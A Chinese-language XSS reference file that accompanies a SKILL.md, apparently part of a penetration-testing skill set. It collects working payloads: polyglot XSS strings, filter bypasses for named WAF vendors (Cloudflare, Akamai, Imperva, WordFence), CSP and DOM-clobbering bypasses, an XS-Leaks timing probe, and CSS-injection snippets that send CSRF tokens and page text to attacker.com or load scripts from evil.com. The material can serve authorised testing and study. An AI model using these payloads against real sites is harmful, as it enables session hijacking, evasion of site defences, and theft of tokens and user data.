# XSS — 扩展场景与真实案例

> 配套 [SKILL.md](./SKILL.md)。包含更多攻击场景、CVE 案例研究和防御绕过技术。

---

## 1. CVE 案例：Django 调试页面 XSS（CVE-2017-12794）

Django 的调试错误页会显示未转义的异常消息。当发生 `UNIQUE` 约束冲突时，重复值会被原样显示：

**攻击流程**：
1. 注册用户名：`<script>alert(1)</script>`
2. 使用相同用户名再次尝试注册
3. Django 抛出带有重复键值的 `IntegrityError`
4. 调试页面渲染：`duplicate key value violates unique constraint... (<script>alert(1)</script>)`
5. 脚本在调试页面上下文中执行

**条件**：生产环境中 `DEBUG=True`（在配置错误的部署中很常见）。

---

## 2. UTF-7 XSS（遗留）

当页面未指定字符集且 Internet Explorer 自动检测编码时：

```text
+/v8 +ADw-script+AD4-alert(1)+ADw-/script+AD4-
```

IE 在 UTF-7 编码下将 `+ADw-` 解释为 `<`。要使其生效，服务器不得设置 `Content-Type: text/html; charset=utf-8`。

**现代相关性**：罕见，但仍在采用 IE 兼容模式的遗留内网应用中存在。

---

## 3. HttpOnly 绕过策略

`HttpOnly` 会阻止 `document.cookie` 读取会话 cookie，但 XSS 仍然可以：

| 技术 | 工作原理 |
|---|---|
| **代理浏览器** | XSS 代表受害者发送已认证请求（带凭据的 XMLHttpRequest/fetch）— 无需窃取 cookie |
| **通过 XSS 实施 CSRF** | 从 DOM 读取 CSRF token → 执行改变状态的操作 |
| **键盘记录器** | 在受害者输入时捕获凭据 |
| **会话骑乘** | 通过注入的 JS 浏览应用，从响应中提取数据 |
| **TRACE 方法** | 历史技术：`TRACE` 会在响应体中回显 cookie（现代服务器已阻止） |

**关键洞察**：HttpOnly 并不能阻止 XSS 利用 — 它只是专门防止 cookie 被窃取。攻击者可以通过代理请求完成受害者能做的所有操作。

---

## 4. XS-Leaks（跨站泄露）场景

XS-Leaks 利用侧信道，在不读取跨源页面内容的情况下推断其信息：

### 基于时序的搜索预言机

```javascript
async function probe(query) {
    const start = performance.now();
    const img = new Image();
    img.src = `https://target.com/search?q=${query}&_=${Date.now()}`;
    await new Promise(r => { img.onload = img.onerror = r; });
    return performance.now() - start;
}

// If search for "admin_secret" takes 200ms vs 50ms for "nonexistent"
// → "admin_secret" has results → information leaked
```

### 放大技术

- 使用会返回大量结果的搜索查询 → 可测量的时序差异
- 结合缓慢的后端操作（正则搜索、数据库全表扫描）
- 帧计数：`window.length` 可揭示跨源页面上的 iframe 数量

### 防御

```
Cache-Control: no-store
```

通过缓存与未缓存响应的时间差来防止时序预言机。此外：不要使用可预测的资源名（例如 `/users/alice/avatar.png`）。

---

## 5. 通过 XSS 实施会话固定

当应用在登录后不重新生成 session ID 时：

**攻击流程**：
1. 攻击者获取一个有效的（未认证的）session ID
2. 攻击者强制受害者浏览器使用此 session ID：
   ```
   https://target.com/setcookie.php?PHPSESSID=attacker_known_value
   ```
3. 受害者登录 — 预先设置的 session ID 现在已认证
4. 攻击者使用同一 session ID → 以受害者身份通过认证

**XSS 变体**：在受害者登录前，通过存储型 XSS 注入 `document.cookie = "PHPSESSID=FIXED_VALUE"`。

**修复**：认证后调用 `session_regenerate_id(true)`。

---

## 6. DOM Clobbering

当 CSP 阻止内联脚本但允许带 name 的 HTML 元素时：

```html
<form id="x"><output id="y">payload</output></form>
<!-- Now document.x.y.value === "payload" -->
<!-- If app code does: element.innerHTML = document.x.y.value → XSS -->
```

当应用信任由元素 ID/name 派生的 DOM 属性时很有用。

---

## 7. XSS POLYGLOT PAYLOADS

```javascript
// 0xsobky universal:
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// s0md3v:
-->'"/></sCript><svG x=">" onload=(co\u006efirm)``>

// brutelogic:
JavaScript://%250Aalert?.(1)//'/*\'/*"/*\"/*`/*\`/*%26LT;LT;*/prompt()//

// Polyglot for multiple contexts:
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouse
over=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>
```

---

## 8. 按厂商划分的 WAF 绕过

### Cloudflare

```html
<svg onload=prompt``>
<!-- Use onnull, onrandom (unknown event handlers pass through) -->
<img src=x onnull=alert(1)>
<!-- Entity encoding: -->
<a href="j&#97;v&#97;scr&#105;pt:alert(1)">click</a>
<!-- Tab/newline in javascript: scheme -->
<a href="java
script:alert(1)">click</a>
```

### Akamai

```html
</script><base href="javascript:/a]/-alert(1)//">
<dETAILS open oNtoggle=alert(1)>
<!-- Mutation: -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

### Incapsula（Imperva）

```html
<!-- jQuery-based bypass: -->
<script>$.globalEval("al"+"ert(1)")</script>
<!-- Data URI in object: -->
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
```

### WordFence（WordPress）

```html
<!-- Entity encoding javascript: -->
<a href="javas&#99;ript:alert(1)">click</a>
<!-- Unicode escapes: -->
<img src=x onerror="&#x61;lert(1)">
```

### Fortiweb

```html
<!-- Unicode tag bypass: -->
\u003e\u003cscript\u003ealert(1)\u003c/script\u003e
```

---

## 9. CSP 绕过技术

### 常见 CSP 绕过

```
# If 'unsafe-inline' is allowed → standard XSS works

# If script-src includes CDN with JSONP:
<script src="https://allowed-cdn.com/jsonp?callback=alert(1)//"></script>

# If script-src includes 'self' + file upload:
Upload JS file → <script src="/uploads/evil.js"></script>

# If base-uri not restricted:
<base href="https://attacker.com/">
<script src="/js/app.js"></script>  <!-- Fetches from attacker.com -->

# If script-src allows data: scheme:
<script src="data:text/javascript,alert(1)"></script>

# If strict-dynamic is used without nonce:
<script>document.createElement('script').src='//evil.com/x.js'</script>
```

### 用于 CSP 绕过的 DOM Clobbering

```html
<!-- Clobber variables used by CSP-nonce scripts -->
<a id="config" href="javascript:alert(1)">
<form id="config"><input name="url" value="javascript:alert(1)"></form>

<!-- Multi-level clobbering: x.y.value -->
<a id=x><a id=x name=y href="javascript:alert(1)">
<!-- document.getElementById('x') returns HTMLCollection -->
<!-- x.y.href = "javascript:alert(1)" -->

<!-- DomPurify bypass with cid: protocol -->
<a id=x href="cid:alert(1)">
<!-- Some sanitizers allow cid: scheme -->

<!-- 3-level deep clobbering via iframe -->
<iframe name=x srcdoc="<a id=y><a id=y name=z href='javascript:alert(1)'>">
<!-- Access: x.y.z.href -->
```

---

## 10. CSS 注入数据外带

当你能注入 CSS 但不能注入 JavaScript 时（在 CSP `style-src 'unsafe-inline'` 下很常见）：

### 属性选择器暴力枚举

```css
/* Extract CSRF token or input values character by character: */
input[name="csrf"][value^="a"] { background: url(https://attacker.com/?token=a); }
input[name="csrf"][value^="b"] { background: url(https://attacker.com/?token=b); }
/* ... for each character ... */
input[name="csrf"][value^="ab"] { background: url(https://attacker.com/?token=ab); }
/* Server receives callback revealing the token prefix that matched */
```

### @font-face + unicode-range 侧信道

```css
/* Detect specific characters in text nodes: */
@font-face { font-family: probe; src: url(https://attacker.com/?char=A); unicode-range: U+0041; }
@font-face { font-family: probe; src: url(https://attacker.com/?char=B); unicode-range: U+0042; }
/* Apply to target element: */
.secret-text { font-family: probe; }
/* Browser only loads font for characters that actually appear in the text */
```

### 连字宽度侧信道

```css
/* Create custom font where specific character sequences have different widths */
/* Use CSS to detect element width changes → infer text content */
/* More complex but works for text nodes that attribute selectors can't reach */
```

### 顺序导入链

```css
/* @import chain for multi-round extraction: */
@import url(https://attacker.com/round1.css);
/* Server returns CSS with selectors for next character based on round 1 results */
/* Each round narrows down the token value */
```
